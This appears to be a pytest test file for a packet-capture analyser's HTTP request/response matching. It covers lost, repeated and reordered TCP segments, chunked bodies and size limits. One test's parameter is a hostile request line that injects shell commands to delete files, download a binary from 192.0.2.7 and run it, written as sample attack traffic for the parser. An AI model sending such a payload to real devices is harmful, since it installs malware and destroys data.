"""Which answer ``--webrequests`` gives each request.

A capture repeats segments, swaps them and lacks some. A request may then be
listed without a status, never with the status of another one.
"""

from __future__ import annotations

import random
import time
from pathlib import Path
from typing import Optional

import pytest
from scapy.all import IP, TCP, Ether, Raw, wrpcap  # type: ignore

from pcapper import webrequests
from pcapper.webrequests import _Connection, analyze_webrequests

CLIENT, SERVER = ("10.0.0.5", 40000), ("93.184.216.34", 80)
FAKE = b"HTTP/1.1 599 Fake\r\nContent-Length: 0\r\n\r\n"


def get(path: str, method: str = "GET", body: bytes = b"") -> bytes:
    length = f"Content-Length: {len(body)}\r\n" if body else ""
    return f"{method} {path} HTTP/1.1\r\nHost: www.example.com\r\n{length}\r\n".encode() + body


def answer(code: int, body: bytes = b"ok") -> bytes:
    return b"HTTP/1.1 %d X\r\nContent-Length: %d\r\n\r\n" % (code, len(body)) + body


class Wire:
    """A client and a server that number what they send; the capture may lack or repeat it."""

    def __init__(self, tmp_path: Path, client: int = 1000, server: int = 5000) -> None:
        self.path = tmp_path / "capture.pcap"
        self.packets: list[object] = []
        self.sent = [client, server]

    def _put(self, who: int, data: bytes, times: int, seq: Optional[int], ack: Optional[int], flags: str) -> None:
        (src, sport), (dst, dport) = (SERVER, CLIENT) if who else (CLIENT, SERVER)
        numbers = dict(
            seq=(self.sent[who] if seq is None else seq) % 2**32,
            ack=(self.sent[1 - who] if ack is None else ack) % 2**32,
        )
        for _ in range(times):
            packet = Ether(src="02:00:00:00:00:01", dst="02:00:00:00:00:02") / IP(src=src, dst=dst)
            packet = packet / TCP(sport=sport, dport=dport, flags=flags, **numbers)
            self.packets.append(packet / Raw(data) if data else packet)
        if seq is None:
            self.sent[who] += len(data) + ("S" in flags)

    def client(self, data: bytes, times: int = 1, seq: Optional[int] = None, ack: Optional[int] = None) -> None:
        self._put(0, data, times, seq, ack, "PA")

    def server(self, data: bytes, times: int = 1, seq: Optional[int] = None, ack: Optional[int] = None) -> None:
        self._put(1, data, times, seq, ack, "PA")

    def handshake(self) -> None:
        self._put(0, b"", 1, None, 0, "S")
        self._put(1, b"", 1, None, None, "SA")

    def summary(self) -> webrequests.WebRequestSummary:
        for number, packet in enumerate(self.packets):
            packet.time = 1_700_000_000 + number / 100  # type: ignore[attr-defined]
        wrpcap(str(self.path), self.packets)
        return analyze_webrequests(self.path, show_status=False)

    def codes(self) -> list[tuple[str, Optional[int]]]:
        summary = self.summary()
        assert not summary.errors
        return [(request.uri, request.response_code) for request in summary.requests]


@pytest.fixture
def wire(tmp_path: Path) -> Wire:
    return Wire(tmp_path)


class TestAnImperfectCapture:
    def test_a_missing_answer_is_not_replaced_by_the_next(self, wire: Wire) -> None:
        wire.client(get("/1"))
        wire.server(answer(403), times=0)
        wire.client(get("/2"))
        wire.server(answer(200))
        assert wire.codes() == [("/1", None), ("/2", 200)]

    @pytest.mark.parametrize("copies", [(2, 1), (1, 2), (2, 2)])
    def test_a_mirrored_direction_is_read_once(self, wire: Wire, copies: tuple[int, int]) -> None:
        for path, code in (("/1", 403), ("/2", 200), ("/3", 404)):
            wire.client(get(path), times=copies[0])
            wire.server(answer(code), times=copies[1])
        assert wire.codes() == [("/1", 403), ("/2", 200), ("/3", 404)]

    def test_swapped_segments_of_a_request(self, wire: Wire) -> None:
        request = b"GET /long HTTP/1.1\r\nCookie: " + b"c" * 2000 + b"\r\n\r\n"
        wire.client(request[:1400])
        wire.client(request[1400:])
        wire.packets.reverse()
        wire.server(answer(200))
        wire.client(get("/2"))
        wire.server(answer(404))
        assert wire.codes() == [("/long", 200), ("/2", 404)]

    def test_segments_missing_from_the_bodies(self, wire: Wire) -> None:
        wire.client(get("/up", "POST", b"a" * 3000)[:-2000])
        wire.client(b"a" * 1000, times=0)
        wire.client(b"a" * 1000)
        wire.server(b"HTTP/1.1 201 X\r\nContent-Length: 4000\r\n\r\n")
        for number in range(4):
            wire.server(b"x" * 1000, times=number % 2)
        wire.client(get("/2"))
        wire.server(answer(404))
        assert wire.codes() == [("/up", 201), ("/2", 404)]

    def test_the_first_segment_captured_late(self, wire: Wire) -> None:
        wire.client(get("/1"))
        wire.server(answer(200))
        wire.client(get("/2"))
        wire.server(answer(404))
        wire.packets.insert(2, wire.packets.pop(0))
        assert wire.codes() == [("/2", 404), ("/1", 200)]

    def test_an_answer_captured_before_its_request(self, wire: Wire) -> None:
        """Two taps merged by time: a HEAD's answer has no body, whatever it declares."""
        wire.client(get("/1", "HEAD"))
        wire.server(b"HTTP/1.1 301 X\r\nContent-Length: 3000\r\n\r\n")
        wire.packets.reverse()
        wire.client(get("/2"))
        wire.server(answer(401))
        assert wire.codes() == [("/1", 301), ("/2", 401)]

    def test_an_answer_whose_head_request_is_missing(self, wire: Wire) -> None:
        wire.client(get("/1", "HEAD"), times=0)
        wire.server(b"HTTP/1.1 301 X\r\nContent-Length: 3000\r\n\r\n")
        wire.client(get("/2"))
        wire.server(answer(401))
        assert wire.codes() == [("/2", 401)]

    def test_an_interim_answer_captured_before_its_request(self, wire: Wire) -> None:
        head = get("/up", "POST", b"abc")[:-3]
        wire.sent[0] += len(head)
        wire.server(b"HTTP/1.1 100 Continue\r\n\r\n")
        wire.client(head, seq=1000, ack=5000)
        wire.client(b"abc")
        wire.server(answer(201))
        assert wire.codes() == [("/up", 201)]

    def test_a_late_request_does_not_take_the_next_answer(self, wire: Wire) -> None:
        wire.client(get("/1"), times=0)
        wire.server(answer(200), times=0)
        wire.client(get("/2"))
        wire.server(answer(302))
        wire.client(get("/1"), seq=1000, ack=5000)
        wire.server(answer(403))  # to a request the capture lacks
        assert sorted(wire.codes()) == [("/1", None), ("/2", 302)]

    def test_a_request_with_too_little_left_to_list_was_answered_too(self, wire: Wire) -> None:
        wire.client(b"GET /1")
        wire.client(b" HTTP/1.1\r\n", times=0)
        wire.client(b"Host: a\r\n\r\n")
        wire.server(answer(206))
        wire.client(get("/2"))
        wire.server(answer(302))
        assert wire.codes() == [("/2", 302)]

    def test_requests_that_do_not_wait_after_a_gap_get_no_code(self, wire: Wire) -> None:
        """The gap held a request: what answers /3 cannot be told."""
        start = wire.sent[1]
        wire.client(get("/1"))
        wire.client(get("/2"), times=0, ack=start)
        wire.client(get("/3"), ack=start)
        for code in (200, 404, 500):
            wire.server(answer(code))
        assert dict(wire.codes())["/3"] is None

    def test_a_capture_that_starts_in_the_middle(self, wire: Wire) -> None:
        wire.server(b"the rest of a body")
        wire.server(answer(500))
        wire.client(get("/1"))
        wire.server(answer(200))
        assert wire.codes() == [("/1", 200)]

    def test_numbers_that_wrap_around(self, tmp_path: Path) -> None:
        wire = Wire(tmp_path, 2**32 - 16, 2**32 - 128)
        for path, code in (("/1", 403), ("/2", 200), ("/3", 404), ("/4", 500)):
            wire.client(get(path))
            wire.server(answer(code, b"y" * 60))
        assert wire.codes() == [("/1", 403), ("/2", 200), ("/3", 404), ("/4", 500)]

    @pytest.mark.parametrize("answers", [1, 2])
    def test_numbers_that_wrap_around_to_zero(self, tmp_path: Path, answers: int) -> None:
        """An acknowledgement of 0 is not always one made by hand."""
        wire = Wire(tmp_path, 1000, 2**32 - answers * len(answer(200)))
        for number in range(4):
            wire.client(get(f"/{number}"), times=2)
            wire.server(answer(200 + number), times=2)
        assert wire.codes() == [("/0", 200), ("/1", 201), ("/2", 202), ("/3", 203)]

    @pytest.mark.parametrize(("flags", "seq", "step", "ack"), [
        ("S", 0, 0, 0),  # scapy's defaults
        ("PA", 0, 0, 0), ("PA", 1, 0, 1), ("PA", 1, 1, 1), ("PA", 1000, 0, 0), ("PA", 1000, 60, 0), ("P", 0, 0, 0),
    ])
    def test_a_capture_made_by_hand_is_read_in_order(self, wire: Wire, flags: str, seq: int, step: int, ack: int) -> None:
        for number, code in enumerate((403, 200, 404)):
            wire._put(0, get(f"/{number}"), 1, seq + number * step, ack, flags)
            wire._put(1, answer(code), 1, seq + number * step, ack, flags)
        assert wire.codes() == [("/0", 403), ("/1", 200), ("/2", 404)]


class TestWhatIsNoMessage:
    def test_a_body_that_looks_like_answers(self, wire: Wire) -> None:
        wire.client(get("/file"))
        wire.client(get("/2"), ack=5000)
        wire.server(b"HTTP/1.1 200 X\r\nContent-Length: %d\r\n\r\n" % (40 * len(FAKE)))
        for _ in range(40):
            wire.server(FAKE, times=2)
        wire.server(answer(404))
        assert wire.codes() == [("/file", 200), ("/2", 404)]

    def test_a_chunked_body_that_looks_like_answers(self, wire: Wire) -> None:
        wire.client(get("/file"))
        wire.client(get("/2"), ack=5000)
        wire.server(b"HTTP/1.1 200 X\r\nTransfer-Encoding: chunked\r\n\r\n%x\r\n" % (2 * len(FAKE)))
        wire.server(FAKE)
        wire.server(FAKE + b"\r\n0\r\nExpires: 0\r\n\r\n")
        wire.server(answer(404))
        assert wire.codes() == [("/file", 200), ("/2", 404)]

    def test_a_body_that_starts_like_a_request_sent_twice(self, wire: Wire) -> None:
        body = get("/embedded")
        wire.client(get("/up", "POST", body)[: -len(body)])
        wire.client(body, times=2)
        wire.server(answer(201))
        assert wire.codes() == [("/up", 201)]

    def test_a_missing_reason_is_not_the_next_header(self, wire: Wire) -> None:
        wire.client(get("/1"))
        wire.server(b"HTTP/1.1 200\r\nServer: nginx\r\nContent-Length: 0\r\n\r\n")
        (request,) = wire.summary().requests
        assert (request.response_code, request.response_name) == (200, "")


class TestConversations:
    def test_a_request_sent_again_is_one_request(self, wire: Wire) -> None:
        wire.client(get("/1"))
        wire.client(get("/1"), seq=1000)
        wire.server(answer(403))
        wire.client(get("/2"))
        wire.server(answer(200))
        assert wire.codes() == [("/1", 403), ("/2", 200)]

    def test_ports_used_again_are_another_connection(self, wire: Wire) -> None:
        wire.handshake()
        wire.client(get("/old"))
        wire.sent = [900_000, 700_000]
        wire.handshake()
        wire.client(get("/new"))
        wire.server(answer(200))
        assert wire.codes() == [("/old", None), ("/new", 200)]

    def test_an_answer_before_the_upload_is_complete(self, wire: Wire) -> None:
        """The 413 went missing and the next request's 200 stood in for it."""
        wire.client(get("/up", "POST", b"a" * 3000)[:-2000])
        wire.server(answer(413))
        wire.client(b"a" * 1000)
        wire.client(b"a" * 1000)
        wire.client(get("/2"))
        wire.server(answer(200))
        assert wire.codes() == [("/up", 413), ("/2", 200)]

    def test_requests_that_do_not_wait(self, wire: Wire) -> None:
        wire.client(get("/1", "HEAD") + get("/2"))
        wire.server(b"HTTP/1.1 200 X\r\nContent-Length: 5000\r\n\r\n" + answer(404))
        wire.client(get("/3"))
        wire.client(get("/4"))
        wire.server(answer(500))
        wire.client(get("/5"))
        wire.server(answer(301))
        wire.server(answer(302))
        assert sorted(wire.codes()) == [("/1", 200), ("/2", 404), ("/3", 500), ("/4", 301), ("/5", 302)]

    def test_switching_protocols_is_the_answer(self, wire: Wire) -> None:
        wire.client(get("/ws"))
        wire.server(b"HTTP/1.1 101 Switching Protocols\r\nUpgrade: websocket\r\n\r\n")
        assert wire.codes() == [("/ws", 101)]

    def test_a_chunked_upload_is_kept(self, wire: Wire) -> None:
        wire.client(b"POST /up HTTP/1.1\r\nTransfer-Encoding: chunked\r\n\r\n6\r\nuser=a\r\n")
        wire.client(b"5;x=y\r\n&pw=b\r\n0\r\n\r\n")
        wire.server(answer(201))
        (request,) = wire.summary().requests
        assert (request.body, request.response_code) == ("user=a&pw=b", 201)


class TestLimits:
    @pytest.mark.parametrize("request_line", ["/hidden", "/" + "a" * 30_000, "/" + "a" * 100_000])
    @pytest.mark.parametrize("headers", [0, 25])
    def test_a_long_request_is_listed(self, wire: Wire, request_line: str, headers: int) -> None:
        """Past 64 KB of headers a request was left out: a way to hide one."""
        fields = "".join(f"X-{number}: {'v' * 4000}\r\n" for number in range(headers))
        data = f"GET {request_line} HTTP/1.1\r\nHost: www.example.com\r\n{fields}\r\n".encode()
        for at in range(0, len(data), 1400):
            wire.client(data[at : at + 1400])
        wire.server(answer(414))
        wire.client(get("/2"))
        wire.server(answer(404))
        (first, code), second = wire.codes()
        assert request_line.startswith(first) and len(first) >= min(len(request_line), 60_000)
        assert (code, second) == (414, ("/2", 404))

    def test_a_body_listed_in_part_is_said_so(self, wire: Wire, monkeypatch) -> None:
        monkeypatch.setattr(webrequests, "MAX_REQUEST_BODY", 100)
        wire.client(get("/up", "POST", b"a" * 3000))
        wire.server(answer(201))
        summary = wire.summary()
        assert [(len(r.body), r.response_code) for r in summary.requests] == [(100, 201)]
        assert "1 request body is listed in part" in summary.errors[0]

    def test_all_bodies_together_have_a_limit(self, wire: Wire, monkeypatch) -> None:
        monkeypatch.setattr(webrequests, "_MAX_LISTED_BODIES", 9000)
        for number in range(3):
            wire.client(get(f"/{number}", "POST", b"a" * 9000))
            wire.server(answer(201))
        summary = wire.summary()
        assert [len(r.body) for r in summary.requests] == [9000, 4096, 4096]
        assert "2 request bodies are listed in part" in summary.errors[0]

    def test_requests_nobody_answers_do_not_pile_up(self, tmp_path: Path, monkeypatch) -> None:
        """A capture of one direction only: every request waits for ever."""
        monkeypatch.setattr(webrequests, "_MAX_HELD_CHARS", 60_000)
        packets = [
            Ether(src="02:00:00:00:00:01", dst="02:00:00:00:00:02") / IP(src=f"10.0.{number // 200}.{number % 200}", dst=SERVER[0])
            / TCP(sport=40000, dport=80, flags="PA", seq=1000, ack=5000) / Raw(get(f"/{number}"))
            for number in range(300)
        ]
        wrpcap(str(tmp_path / "a.pcap"), packets)
        open_at_once: list[int] = []
        monkeypatch.setattr(
            _Connection, "close", lambda self, close=_Connection.close: (open_at_once.append(self.held), close(self))[1]
        )
        summary = analyze_webrequests(tmp_path / "a.pcap", show_status=False)
        assert sorted(int(r.uri[1:]) for r in summary.requests) == list(range(300))
        assert len(open_at_once) == 300 and min(open_at_once) > webrequests._CONNECTION_CHARS

    @pytest.mark.parametrize("length", [b"Content-Length: 14000000\r\n", b""])
    def test_a_download_costs_what_its_size_does(self, monkeypatch, length: bytes) -> None:
        """The buffer was joined and searched from its start for every packet:
        16 MB took 15 s, twice that four times as long."""
        searched = 0
        find = webrequests._Side.find

        def counted(side, text, start):  # type: ignore[no-untyped-def]
            nonlocal searched
            searched += len(text) - start
            return find(side, text, start)

        monkeypatch.setattr(webrequests._Side, "find", counted)
        connection = _Connection((CLIENT, SERVER), lambda _request: None)
        text = (b"HTTP/1.1 200 OK\r\n" + length + b"\r\n").decode()
        seq = 5000
        for number in range(10_000):
            connection.segment(1, seq, 1000, text, (number, 0.0))
            seq += len(text)
            text = "a" * 1400
        assert searched < (100_000 if length else 15_000_000)
        assert connection.held < 10_000


def _conversation(rng: random.Random, imitate: bool) -> tuple[list[tuple[int, int, int, bytes]], dict[str, int]]:
    """What a client and a server send, some bodies made of answers, and the code of each path."""
    sent, segments, codes = [rng.randrange(2**32), rng.randrange(2**32)], [], {}

    def send(who: int, data: bytes) -> None:
        size, ack = rng.choice([1460, 536, 100, 7]), sent[1 - who]
        for at in range(0, len(data), size):
            segments.append((who, sent[who] % 2**32, ack % 2**32, data[at : at + size]))
            sent[who] += len(data[at : at + size])

    for number in range(rng.randrange(1, 8)):
        method, code = rng.choice(["GET", "GET", "HEAD", "POST"]), rng.choice([200, 204, 302, 304, 401, 404, 500])
        codes[f"/{number}"] = code
        body = bytes(rng.choice(b"ab=&\r\n") for _ in range(rng.choice([1, 300]))) if method == "POST" else b""
        request = get(f"/{number}", method, body)
        if body and rng.random() < 0.5:
            send(0, request[: -len(body)])
            send(1, b"HTTP/1.1 100 Continue\r\n\r\n")
            send(0, body)
        else:
            send(0, request)
        body = rng.choice([b"", b"z" * 700, b"z" * 90 + FAKE * 3 if imitate else b"zz"])
        head = b"HTTP/1.1 %d X\r\n" % code
        if rng.random() < 0.3:
            head, body = head + b"Transfer-Encoding: chunked\r\n\r\n", b"%x\r\n%s\r\n0\r\n\r\n" % (len(body), body) if body else b"0\r\n\r\n"
        else:
            head += b"Content-Length: %d\r\n\r\n" % len(body)
        send(1, head if method == "HEAD" or code in (204, 304) else head + body)
    return segments, codes


@pytest.mark.parametrize("damage", ["none", "repeated", "one direction late", "lost", "lost and repeated", "cut"])
def test_no_request_has_the_answer_to_another(damage: str) -> None:
    rng, listed_codes = random.Random(damage), 0
    lossy = "lost" in damage or damage == "cut"  # then nothing tells a body without its headers from an answer
    for _ in range(250):
        segments, codes = _conversation(rng, imitate=not lossy)
        first, rest = segments[0], segments[1:]
        if "lost" in damage:
            rest = [segment for segment in rest if rng.random() > 0.1]
        if "repeated" in damage:
            rest = [segment for segment in rest for _ in range(rng.choice([1, 1, 2]))]
        if damage == "one direction late":
            late, by = rng.randrange(2), rng.choice([1, 3, 12]) + 0.5
            rest = [s for _at, s in sorted(((i + by * (s[0] == late), s) for i, s in enumerate(rest)), key=lambda x: x[0])]
        if damage == "cut":
            rest = [(who, seq, ack, data[:90]) for who, seq, ack, data in rest]
        done: list[webrequests._Request] = []
        connection = _Connection((CLIENT, SERVER), done.append)
        for number, (who, seq, ack, data) in enumerate([first] + rest):
            connection.segment(who, seq, ack, data.decode("latin-1"), (number, 0.0))
        connection.close()
        assert connection.kept == 0 or connection.early
        found = [(str(r.message["uri"]), r.answer.code if r.answer else None) for r in done]
        assert len(dict(found)) == len(found), found
        assert all(code in (None, codes[path]) for path, code in found), (found, codes)
        listed_codes += sum(code is not None for _path, code in found)
        if damage in ("none", "repeated"):
            assert dict(found) == codes
        elif damage == "one direction late":
            assert dict(found).keys() == codes.keys()
    assert listed_codes > 500


@pytest.mark.parametrize("line, uri", [
    ("GET /shell?cd+/tmp;rm+-rf+*;wget+ http://192.0.2.7/arm;sh+/tmp/arm HTTP/1.1", "/shell?cd+/tmp;rm+-rf+*;wget+ http://192.0.2.7/arm;sh+/tmp/arm"),
    ("GET /a b  c\td HTTP/1.0", "/a b  c\td"), ("GET /cgi-bin/x?" + "a b " * 15 + "c HTTP/1.1", "/cgi-bin/x?" + "a b " * 15 + "c"),
])
def test_blanks_in_an_address(wire: Wire, line: str, uri: str) -> None:
    """Attacks on cameras and routers leave them in, and servers take it."""
    wire.client(line.encode() + b"\r\nHost: 127.0.0.1\r\n\r\n")
    wire.server(answer(200))
    wire.client(get("/2"))
    wire.server(answer(404))
    assert wire.codes() == [(uri, 200), ("/2", 404)]


def test_a_sentence_is_no_request(wire: Wire) -> None:
    wire.client(b"search for the HTTP/1.1 text, get on with HTTP/1.1\r\nand so on\r\n\r\n")
    assert wire.codes() == []


@pytest.mark.parametrize("method", ["BITS_POST", "CCM_POST", "RPC_IN_DATA", "RPC_OUT_DATA"])
def test_methods_that_microsoft_made_up(wire: Wire, method: str) -> None:
    wire.client(get("/x", method))
    wire.server(answer(200))
    summary = wire.summary()
    assert [(row.method, row.uri, row.response_code) for row in summary.requests] == [(method, "/x", 200)]


def test_hostile_text_is_read_in_time() -> None:
    from pcapper.files import _HTTP_MESSAGE_RE

    for text in ("GET /a " * 60_000, ("GET /" + "x " * 18) * 10_000, "GET /" + "a" * 400_000, "GET /a" + "\t" * 400_000, "A" * 400_000):
        begin = time.perf_counter()
        assert webrequests._MESSAGE_RE.search(text) is None and _HTTP_MESSAGE_RE.search(text.encode()) is None
        assert time.perf_counter() - begin < 3
